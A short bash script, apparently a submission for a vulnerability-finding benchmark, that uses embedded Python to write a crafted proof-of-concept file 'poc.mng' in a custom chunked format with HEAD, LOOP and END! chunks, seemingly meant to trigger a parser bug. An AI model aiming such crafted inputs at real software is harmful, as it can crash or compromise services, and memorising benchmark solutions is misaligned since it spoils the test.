#!/bin/bash
set -e

mkdir -p /app/submission

python3 - <<'PYTHON'
from pathlib import Path
import struct


def chunk(kind: bytes, payload: bytes) -> bytes:
    checksum = (sum(kind) + sum(payload)) & 0xFFFFFFFF
    return (
        struct.pack(">I", len(payload))
        + kind
        + payload
        + struct.pack(">I", checksum)
    )


poc = b"".join(
    [
        b"MINIMNG\x00",
        chunk(b"HEAD", struct.pack(">II", 1, 1)),
        chunk(b"LOOP", b"\x01"),
        chunk(b"END!", b""),
    ]
)

Path("/app/submission/poc.mng").write_bytes(poc)
PYTHON
